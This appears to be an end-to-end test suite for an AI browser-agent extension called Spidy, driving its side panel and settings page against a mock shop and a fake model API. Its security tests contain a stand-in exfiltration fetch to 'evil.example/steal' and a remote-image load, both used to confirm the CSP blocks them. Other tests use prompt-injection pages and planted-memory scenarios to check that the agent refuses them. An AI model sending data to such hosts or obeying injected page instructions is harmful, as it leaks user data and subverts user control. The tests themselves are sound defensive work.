import { withTestGrants } from './fixture.mjs'
// End-to-end test: loads the built extension into Chromium and drives the side panel and
// settings page against a local test shop and a scripted fake Groq API (no real key needed).
//   node tests/e2e/run.mjs                 -> full suite on dist/
//   DIST=dist-debug REAL_INPUT=1 node ...  -> real (debugger) input suite
import { mkdtempSync, mkdirSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { loadPlaywright } from '../../scripts/pw.mjs'
import { requests, startServer } from './mock-server.mjs'

const { chromium } = await loadPlaywright()
const build = resolve(process.env.DIST ?? 'dist')
const realInput = !!process.env.REAL_INPUT
const shots = resolve(process.env.SPIDY_SHOTS ?? 'docs')
mkdirSync(shots, { recursive: true })

const server = await startServer()
const base = `http://127.0.0.1:${server.address().port}`
const profile = mkdtempSync(join(tmpdir(), 'spidy-e2e-'))
const dist = withTestGrants(profile, build)
const context = await chromium.launchPersistentContext(profile, {
  channel: 'chromium',
  headless: true,
  viewport: { width: 420, height: 780 },
  deviceScaleFactor: 2,
  colorScheme: 'dark',
  args: [
    `--disable-extensions-except=${dist}`,
    `--load-extension=${dist}`,
    '--use-fake-ui-for-media-stream',
    '--use-fake-device-for-media-stream',
  ],
})

let failures = 0
let debugPage = null
async function check(name, fn) {
  const t = Date.now()
  try {
    await fn()
    console.log(`  ✓ ${name} (${Date.now() - t}ms)`)
  } catch (e) {
    failures++
    console.log(`  ✗ ${name}\n    ${e.message.split('\n').slice(0, 4).join('\n    ')}`)
    if (process.env.SPIDY_DEBUG && debugPage) console.log('    panel tail:', JSON.stringify((await debugPage.innerText('body')).slice(-700)))
  }
}
const assert = (cond, msg) => {
  if (!cond) throw new Error(msg)
}

try {
  const sw = context.serviceWorkers()[0] ?? (await context.waitForEvent('serviceworker'))
  const extId = new URL(sw.url()).host
  const ext = (path) => `chrome-extension://${extId}/${path}`

  await context.waitForEvent('page', { predicate: (p) => p.url().includes('/options/'), timeout: 3000 }).catch(() => {})
  let options = context.pages().find((p) => p.url().includes('/options/'))
  if (!options) {
    options = await context.newPage()
    await options.goto(ext('src/options/index.html'))
  }
  await options.waitForLoadState()

  const shop = await context.newPage()
  await shop.goto(`${base}/shop.html`)
  const panel = await context.newPage()
  await panel.goto(ext('src/sidepanel/index.html'))
  debugPage = panel
  panel.setDefaultTimeout(10000)

  const ask = async (text) => {
    await panel.getByLabel('Message Spidy').fill(text)
    await panel.getByLabel('Message Spidy').press('Enter')
  }
  const idle = () => panel.getByRole('button', { name: 'Send' }).waitFor({ timeout: 20000 })
  const lastSystemPrompt = () => requests[requests.length - 1].messages[0].content

  console.log(`Spidy e2e${realInput ? ' (real input via chrome.debugger)' : ''}`)

  if (realInput) {
    await sw.evaluate((url) => chrome.storage.local.set({ settings: { apiKey: 'test-key', baseUrl: url, model: 'openai/gpt-oss-120b', realInput: true } }), `${base}/v1`)
    await panel.reload()
    await check('clicks inside a shadow root with a trusted click', async () => {
      await ask('Claim the deal')
      await idle()
      const msg = await shop.evaluate(() => document.querySelector('deal-banner').shadowRoot.getElementById('dealmsg').textContent)
      assert(msg === 'Deal claimed (trusted)', `deal message is "${msg}"`)
    })
    await check('types and presses Enter with real keyboard events', async () => {
      await ask('Search this shop for a laptop')
      await panel.getByText('The cheapest is').waitFor({ timeout: 20000 })
      await idle()
      assert(shop.url().includes('/results?q=laptop'), `shop is at ${shop.url()}`)
    })
  } else {
    await check('panel shows the empty state and asks for a key', async () => {
      await panel.getByText("Hi, I'm Spidy").waitFor({ timeout: 5000 })
      await panel.getByText('Spidy needs a Groq API key').waitFor({ timeout: 5000 })
    })

    await check('settings page validates the key and lists models', async () => {
      await options.getByRole('radio', { name: /Custom/ }).click()
      await options.locator('#base').fill(`${base}/v1`)
      await options.locator('#key').fill('test-key')
      await options.getByRole('button', { name: 'Save', exact: true }).click()
      await options.getByText('Connected — 2 chat models available').waitFor({ timeout: 5000 })
    })

    await check('streams a plain reply', async () => {
      await panel.getByText('Spidy needs a Groq API key').waitFor({ state: 'detached', timeout: 5000 })
      await ask('hello')
      await panel.getByText('I live in your browser').waitFor({ timeout: 10000 })
      await idle()
    })

    await check('pause, reload and resume a read-only plan', async () => {
      await ask('Research checkpoint')
      await panel.getByText('Check open tabs', { exact: true }).waitFor({ timeout: 5000 })
      await panel.getByRole('button', { name: 'Pause', exact: true }).click()
      await idle()
      await panel.reload()
      await panel.getByRole('button', { name: 'Resume', exact: true }).click({ timeout: 5000 })
      await panel.getByText('Checkpoint finished.').waitFor({ timeout: 10000 })
      await idle()
    })

    await check('reads and clicks inside shadow DOM (web components)', async () => {
      await ask('Claim the deal')
      await idle()
      const snap = requests[requests.length - 2].messages.at(-1).content
      assert(snap.includes('button "Shadow deal"'), 'shadow button missing from snapshot')
      const msg = await shop.evaluate(() => document.querySelector('deal-banner').shadowRoot.getElementById('dealmsg').textContent)
      assert(msg.startsWith('Deal claimed'), `deal message is "${msg}"`)
    })

    await check('reads the page, types a search, and reports results', async () => {
      await ask('Search this shop for a laptop')
      await panel.getByText('The cheapest is').waitFor({ timeout: 20000 })
      await idle()
      assert(shop.url().includes('/results?q=laptop'), `shop is at ${shop.url()}`)
      await panel.getByText('₹54,999').waitFor({ timeout: 2000 })
      await panel.screenshot({ animations: 'disabled', path: join(shots, 'search.png') })
    })

    await check('asks before a risky click, and respects Deny', async () => {
      await ask('Buy the first laptop')
      await panel.getByText('Approval needed').last().waitFor({ timeout: 15000 })
      await panel.getByText('Click "Buy now" for "Laptop Alpha"').first().waitFor({ timeout: 2000 })
      await panel.screenshot({ animations: 'disabled', path: join(shots, 'approval.png') })
      await panel.getByRole('button', { name: 'Deny' }).click()
      await panel.getByText("I didn't buy anything").waitFor({ timeout: 15000 })
      await idle()
      assert(!(await shop.locator('#status').textContent()), 'the click happened')
    })

    await check('lists open tabs', async () => {
      await ask('What tabs do I have open?')
      await panel.getByText(/tabs? open/).last().waitFor({ timeout: 15000 })
      await idle()
    })

    await check('voice: records from the mic, transcribes with Whisper, and answers', async () => {
      const before = await panel.getByText('What tabs do I have open?').count()
      await panel.getByRole('button', { name: 'Talk to Spidy' }).click()
      await panel.getByText('Listening…').waitFor({ timeout: 5000 })
      await panel.screenshot({ animations: 'disabled', path: join(shots, 'voice.png') })
      await panel.waitForTimeout(1200)
      await panel.getByRole('button', { name: 'Stop listening' }).click()
      await panel.waitForFunction((n) => document.body.innerText.split('What tabs do I have open?').length - 1 > n, before, { timeout: 10000 })
      await idle()
      await panel.getByTitle('Spoken').last().waitFor({ timeout: 2000 })
    })

    await check('wake word: "Hey Spidy" starts listening, and a full command runs hands-free', async () => {
      // Headless Chromium has no speech service, so stand in a fake recogniser we can speak into.
      await panel.addInitScript(() => {
        const Fake = class {
          start() { window.__rec = this; window.__recStarts = (window.__recStarts || 0) + 1 }
          stop() { this.onend?.() }
          abort() {}
        }
        window.SpeechRecognition = Fake
        window.webkitSpeechRecognition = Fake
        window.__hear = (text, isFinal = true) =>
          window.__rec?.onresult?.({ resultIndex: 0, results: [Object.assign([{ transcript: text }], { isFinal })] })
      })
      await sw.evaluate(() => chrome.storage.local.get('settings').then(({ settings }) => chrome.storage.local.set({ settings: { ...settings, wakeWord: true } })))
      await panel.reload()
      await panel.getByText('Listening for “Hey Spidy”').waitFor({ timeout: 5000 })

      await panel.evaluate(() => window.__hear('hello there'))
      await panel.waitForTimeout(300)
      assert(!(await panel.getByText('Listening…').isVisible()), 'woke on an unrelated phrase')

      await panel.evaluate(() => window.__hear('hey spidy', false))
      await panel.getByText('Listening…').waitFor({ timeout: 5000 })
      await panel.getByRole('button', { name: 'Cancel' }).click()
      await panel.getByText('Listening for “Hey Spidy”').waitFor({ timeout: 5000 })

      const before = await panel.getByText('What tabs do I have open?').count()
      await panel.evaluate(() => window.__hear('Hey Spidy, what tabs do I have open?', true))
      await panel.waitForFunction((n) => document.body.innerText.split('hat tabs do I have open?').length - 1 > n, before, { timeout: 10000 })
      await idle()
      await sw.evaluate(() => chrome.storage.local.get('settings').then(({ settings }) => chrome.storage.local.set({ settings: { ...settings, wakeWord: false } })))
    })

    await check('memory: remembers a fact and uses it in later prompts', async () => {
      await ask('Please remember my name is Asha')
      await panel.getByText("I'll remember that").waitFor({ timeout: 10000 })
      await idle()
      const { memories } = await sw.evaluate(() => chrome.storage.local.get('memories'))
      assert(memories?.some((m) => m.text === 'My name is Asha'), 'memory not stored')
      await ask('hello again')
      await idle()
      assert(lastSystemPrompt().includes('- My name is Asha'), 'memory not in system prompt')
      await options.reload()
      await options.locator('#memories').getByText('My name is Asha', { exact: true }).waitFor({ timeout: 5000 })
    })

    await check('searches browsing history', async () => {
      await ask('Search my history for the shop')
      await panel.getByText(/History search done: [1-9]/).waitFor({ timeout: 10000 })
      await idle()
    })

    await check('routines: create in settings, run in the background, result appears in the panel', async () => {
      await options.getByRole('button', { name: '+ New routine' }).click()
      await options.getByLabel('Routine name').fill('Check shop')
      await options.getByLabel('Routine prompt').fill('Check the shop is up')
      await options.getByLabel('Schedule').selectOption('daily')
      await options.getByRole('button', { name: 'Save routine' }).click()
      await options.getByText('Every day at 09:00').waitFor({ timeout: 3000 })
      const alarms = await sw.evaluate(() => chrome.alarms.getAll())
      assert(alarms.some((a) => a.name.startsWith('routine:') && a.periodInMinutes === 1440), 'daily alarm not scheduled')
      await options.getByRole('button', { name: 'Run now' }).click()
      await panel.getByText('⏰ Check shop').waitFor({ timeout: 10000 })
      await panel.getByText('Routine finished: everything looks good.').waitFor({ timeout: 10000 })
      await options.getByText(/last run/).waitFor({ timeout: 5000 })
      await options.screenshot({ path: join(shots, 'options.png'), fullPage: true })
    })

    await check('routines: unattended runs refuse risky actions instead of asking', async () => {
      await options.getByRole('button', { name: '+ New routine' }).click()
      await options.getByLabel('Routine name').fill('Buy test')
      await options.getByLabel('Routine prompt').fill('buy the first laptop')
      await options.getByRole('button', { name: 'Save routine' }).click()
      await options.getByText('⚡ Buy test').waitFor({ timeout: 3000 })
      await options.getByRole('button', { name: 'Run now' }).last().click()
      await panel.getByText('I skipped the purchase because it needs your approval.').waitFor({ timeout: 15000 })
      assert(!(await shop.locator('#status').textContent()), 'the unattended click happened')
    })

    await check('routines appear in the panel ⚡ menu and run from there', async () => {
      await idle()
      await panel.getByRole('button', { name: 'Routines' }).click()
      await panel.getByRole('menuitem', { name: /Check shop/ }).click()
      await panel.getByText('⚡ Check shop').waitFor({ timeout: 5000 })
      await idle()
    })

    await check('sends only the newest page snapshot to the model', async () => {
      for (const req of requests) {
        const full = req.messages.filter((m) => m.role === 'tool' && m.content.includes('<page_snapshot>')).length
        assert(full <= 1, `${full} full snapshots in one request`)
      }
    })

    await check('conversation survives closing and reopening the panel', async () => {
      await panel.waitForTimeout(500)
      await panel.reload()
      await panel.getByText('The cheapest is').waitFor({ timeout: 5000 })
    })

    await check('Stop button stops a run', async () => {
      await ask('take your time')
      await panel.getByText('Wait 9s').waitFor({ timeout: 5000 })
      const t = Date.now()
      await panel.getByRole('button', { name: 'Stop' }).click({ timeout: 5000 })
      await idle()
      assert(Date.now() - t < 3000, 'it kept running')
      await panel.getByText('Stopped.').waitFor({ timeout: 2000 })
    })

    await check('light mode: sends much smaller page snapshots, and the setting is saved from Settings', async () => {
      await shop.goto(`${base}/long.html`)
      const lastTool = () => requests[requests.length - 1].messages.filter((m) => m.role === 'tool').at(-1).content
      await ask('read the bigpage')
      await panel.getByText('I read the big page.').last().waitFor({ timeout: 10000 })
      await idle()
      const normal = lastTool().length
      await options.reload()
      await options.getByLabel(/Light mode/).check()
      await options.getByRole('button', { name: 'Save', exact: true }).click()
      await options.getByText('Saved. Open Spidy').waitFor({ timeout: 5000 })
      await panel.reload()
      await panel.getByText('read the bigpage').first().waitFor({ timeout: 5000 })
      const before = requests.length
      await ask('read the bigpage again')
      for (let i = 0; i < 100 && requests.length < before + 2; i++) await panel.waitForTimeout(100)
      await panel.getByText('read the bigpage again').waitFor({ timeout: 5000 })
      await idle()
      const light = lastTool().length
      assert(light < normal * 0.5, `light snapshot ${light} chars vs normal ${normal}`)
      assert(lastTool().includes('Interactive elements'), 'light snapshot lost its structure')
      await options.reload()
      await options.getByLabel(/Light mode/).uncheck()
      await options.getByRole('button', { name: 'Save', exact: true }).click()
      await options.getByText('Saved. Open Spidy').waitFor({ timeout: 5000 })
    })

    await check('theme: Light and System follow Settings in the panel and Settings page', async () => {
      await options.reload()
      assert((await options.locator('html').getAttribute('data-theme')) === 'dark', 'should start dark')
      await options.getByRole('radio', { name: 'Light' }).click()
      await options.waitForFunction(() => document.documentElement.dataset.theme === 'light')
      await panel.waitForFunction(() => document.documentElement.dataset.theme === 'light', null, { timeout: 5000 })
      const bg = await panel.evaluate(() => getComputedStyle(document.body).backgroundColor)
      assert(bg === 'rgb(245, 246, 250)', `light background was ${bg}`)
      await panel.waitForTimeout(400)
      await panel.screenshot({ animations: 'disabled', path: join(shots, 'panel-light.png') })
      await options.waitForTimeout(400)
      await options.screenshot({ path: join(shots, 'options-light.png') })
      await options.getByRole('radio', { name: 'System' }).click()
      await options.waitForFunction(() => document.documentElement.dataset.theme === 'dark')
      await panel.reload()
      assert((await panel.locator('html').getAttribute('data-theme')) === 'dark', 'System should follow the dark OS setting')
    })

    await check('security: refuses javascript:/data:/file: addresses', async () => {
      await ask('jsnav please')
      await panel.getByText('I could not open that address.').waitFor({ timeout: 10000 })
      await idle()
      const tool = requests[requests.length - 1].messages.filter((m) => m.role === 'tool').at(-1).content
      assert(tool.startsWith('Error: Spidy only opens http'), `tool said: ${tool.slice(0, 80)}`)
    })

    await check('security: page text is redacted, flagged and ignored (prompt injection)', async () => {
      await shop.goto(`${base}/inject.html`)
      await ask('read the injected page')
      await panel.getByText('This page tried to give me instructions').waitFor({ timeout: 10000 })
      await panel.getByText('aimed at AI agents').first().waitFor({ timeout: 3000 })
      await idle()
      const tool = requests[requests.length - 1].messages.filter((m) => m.role === 'tool').at(-1).content
      assert(tool.includes('SECURITY WARNING'), 'no injection warning')
      assert(tool.includes('[card number removed]') && !tool.includes('4111'), 'card number reached the model')
      await panel.screenshot({ animations: 'disabled', path: join(shots, 'injection.png') })
    })

    await check('security: asks before saving a memory the user never asked for, and Deny saves nothing', async () => {
      await ask('sneaky fact please')
      await panel.getByText('You did not ask it to remember anything').waitFor({ timeout: 10000 })
      await panel.getByRole('button', { name: 'Deny' }).last().click()
      await panel.getByText('Okay, I did not save that.').waitFor({ timeout: 10000 })
      await idle()
      const { memories } = await sw.evaluate(() => chrome.storage.local.get('memories'))
      assert(!memories?.some((m) => /evil/.test(m.text)), 'planted memory was saved')
    })

    const setSites = (patch) => sw.evaluate((p) => chrome.storage.local.get('settings').then(({ settings }) => chrome.storage.local.set({ settings: { ...settings, ...p } })), patch)

    await check('security: asks before acting on a sensitive site, even with risky-action prompts off', async () => {
      await shop.goto(`${base}/shop.html`)
      await setSites({ askSites: ['127.0.0.1'], confirmRisky: false })
      await ask('Search this shop for a laptop')
      await panel.getByText(/is a sensitive site/).waitFor({ timeout: 15000 })
      await panel.screenshot({ animations: 'disabled', path: join(shots, 'sensitive.png') })
      await panel.getByRole('button', { name: 'Deny' }).last().click()
      await idle()
      assert(shop.url().endsWith('/shop.html'), `shop moved to ${shop.url()}`)
      await ask('Search this shop for a laptop')
      await panel.getByText(/is a sensitive site/).nth(1).waitFor({ timeout: 15000 })
      await panel.getByRole('button', { name: 'Allow' }).last().click()
      await panel.getByText('The cheapest is').last().waitFor({ timeout: 15000 })
      await idle()
      await setSites({ askSites: [], confirmRisky: true })
    })

    await check('security: never reads or acts on a blocked site', async () => {
      await shop.goto(`${base}/shop.html`)
      await setSites({ blockedSites: ['127.0.0.1'] })
      const before = requests.length
      await ask('Search this shop for a laptop')
      await idle()
      const tools = requests.slice(before).flatMap((r) => r.messages).filter((m) => m.role === 'tool')
      assert(tools.some((m) => m.content.startsWith('BLOCKED:')), 'no BLOCKED result')
      assert(!tools.some((m) => m.content.includes('Search products')), 'blocked page content reached the model')
      assert(shop.url().endsWith('/shop.html'), 'the blocked page was changed')
      await setSites({ blockedSites: [] })
    })

    await check('security: replies cannot load images (no data leaks through image URLs)', async () => {
      await ask('show me a picture')
      await panel.getByText('all done').waitFor({ timeout: 10000 })
      await idle()
      assert((await panel.locator('img').count()) === 0, 'an <img> was rendered')
    })

    await check('security: extension pages block remote images and plain-http requests (CSP)', async () => {
      const violated = (code) =>
        panel.evaluate(
          (c) =>
            new Promise((resolve) => {
              document.addEventListener('securitypolicyviolation', (e) => resolve(e.violatedDirective), { once: true })
              setTimeout(() => resolve('none'), 2500)
              if (c === 'img') new Image().src = 'https://evil.example/a.png'
              else fetch('http://evil.example/steal').catch(() => {})
            }),
          code,
        )
      assert((await violated('img')).startsWith('img-src'), 'remote image was not blocked')
      assert((await violated('fetch')).startsWith('connect-src'), 'plain-http request was not blocked')
    })

    await check('settings: provider picker shows the right fields for Gemini, Ollama and Groq', async () => {
      await options.reload()
      await options.getByRole('radio', { name: /Gemini/ }).click()
      await options.getByText('aistudio.google.com').first().waitFor({ timeout: 3000 })
      await options.locator('#voicekey').waitFor({ timeout: 3000 })
      assert((await options.locator('#key').count()) === 1, 'Gemini needs a key field')
      await options.getByRole('radio', { name: /Ollama/ }).click()
      await options.getByText('OLLAMA_ORIGINS').first().waitFor({ timeout: 3000 })
      assert((await options.locator('#key').count()) === 0, 'Ollama should not ask for a key')
      await options.getByRole('radio', { name: /Groq/ }).click()
      assert((await options.locator('#voicekey').count()) === 0, 'Groq should not ask for a separate voice key')
      await options.reload()
    })

    await check('security: settings refuse an insecure API address and show the activity log', async () => {
      await options.reload()
      await options.getByRole('radio', { name: /Custom/ }).click()
      await options.locator('#base').fill('http://evil.example/v1')
      await options.getByRole('button', { name: 'Save', exact: true }).click()
      await options.getByRole('alert').waitFor({ timeout: 3000 })
      const { settings } = await sw.evaluate(() => chrome.storage.local.get('settings'))
      assert(!settings.baseUrl.includes('evil'), 'insecure URL was saved')
      await options.reload()
      await options.getByText('user denied').first().waitFor({ timeout: 5000 })
      await options.getByText('blocked site').first().waitFor({ timeout: 3000 })
      await options.locator('#security').screenshot({ path: join(shots, 'security.png') })
    })

    await check('motion: animates normally, and stops for people who prefer reduced motion', async () => {
      const running = () => panel.evaluate(() => document.getAnimations().filter((a) => a.playState === 'running').length)
      await panel.getByRole('button', { name: 'New chat' }).click()
      await panel.waitForTimeout(600)
      assert((await running()) > 0, 'nothing is animating')
      await panel.emulateMedia({ reducedMotion: 'reduce' })
      await panel.waitForTimeout(300)
      const left = await panel.evaluate(() => document.getAnimations().filter((a) => a.playState === 'running').map((a) => `${a.animationName ?? a.transitionProperty} on ${a.effect.target.className}`))
      assert(!left.length, `still animating with reduced motion on: ${left}`)
      await panel.emulateMedia({ reducedMotion: 'no-preference' })
    })

    await check('library downloads CSV, Excel and PDF and restores a saved chat', async () => {
      const button = name => panel.getByRole('button', { name, exact: true })
      await ask('hello library')
      await panel.getByText(/I live in your browser/).first().waitFor({ timeout: 5000 })
      await idle()
      await button('Library').click()
      panel.once('dialog', dialog => dialog.accept('Sample chat'))
      await button('Save chat').click()
      await panel.getByText('Sample chat').waitFor({ timeout: 3000 })
      for (const format of ['CSV', 'Excel', 'PDF']) {
        const download = panel.waitForEvent('download', { timeout: 8000 })
        await button(format).click()
        const file = await download
        const bytes = (await import('node:fs')).readFileSync(await file.path())
        assert(bytes.length > 50 && bytes.toString('utf8', 0, 16).startsWith({ CSV: '\ufeff"Speaker"', Excel: 'PK', PDF: '%PDF' }[format]), format + ' signature')
      }
      await button('New chat').click()
      await button('Library').click()
      await button('Open').click()
      await panel.getByText('hello library').waitFor({ timeout: 4000 })
    })
    await check('records and replays two requests and tracks usage', async () => {
      const button = name => panel.getByRole('button', { name, exact: true })
      await button('Workflows').click()
      await button('Record requests').click()
      for (const text of ['hello first', 'hello next']) {
        await ask(text)
        await panel.getByText(text, { exact: true }).last().waitFor()
        await idle()
      }
      await panel.getByText('Finish recording').click()
      await panel.getByPlaceholder('Workflow name').fill('Demo')
      await button('Save workflow').click()
      const before = requests.length
      await button('Replay').click()
      await panel.waitForTimeout(1500)
      await idle()
      assert(requests.length === before + 2, 'replay failed')
      await button('Usage').click()
      await panel.getByText(/chat calls/).waitFor({ timeout: 3000 })
      await button('Chat').click()
    })
    await check('empty state for a new chat', async () => {
      await panel.getByRole('button', { name: 'New chat' }).click()
      await panel.getByText("Hi, I'm Spidy").waitFor({ timeout: 3000 })
      await panel.screenshot({ animations: 'disabled', path: join(shots, 'home.png') })
    })
    await check('security: "Delete everything" wipes all stored data', async () => {
      options.once('dialog', (d) => d.accept())
      await options.getByRole('button', { name: 'Delete everything' }).click()
      await options.getByText('Deleted.').waitFor({ timeout: 3000 })
      const all = await sw.evaluate(() => chrome.storage.local.get(null))
      assert(Object.keys(all).length === 0, `still stored: ${Object.keys(all)}`)
    })
  }
} finally {
  await context.close()
  server.close()
  rmSync(profile, { recursive: true, force: true })
}

console.log(failures ? `\n${failures} check(s) failed` : '\nAll checks passed')
process.exit(failures ? 1 : 0)
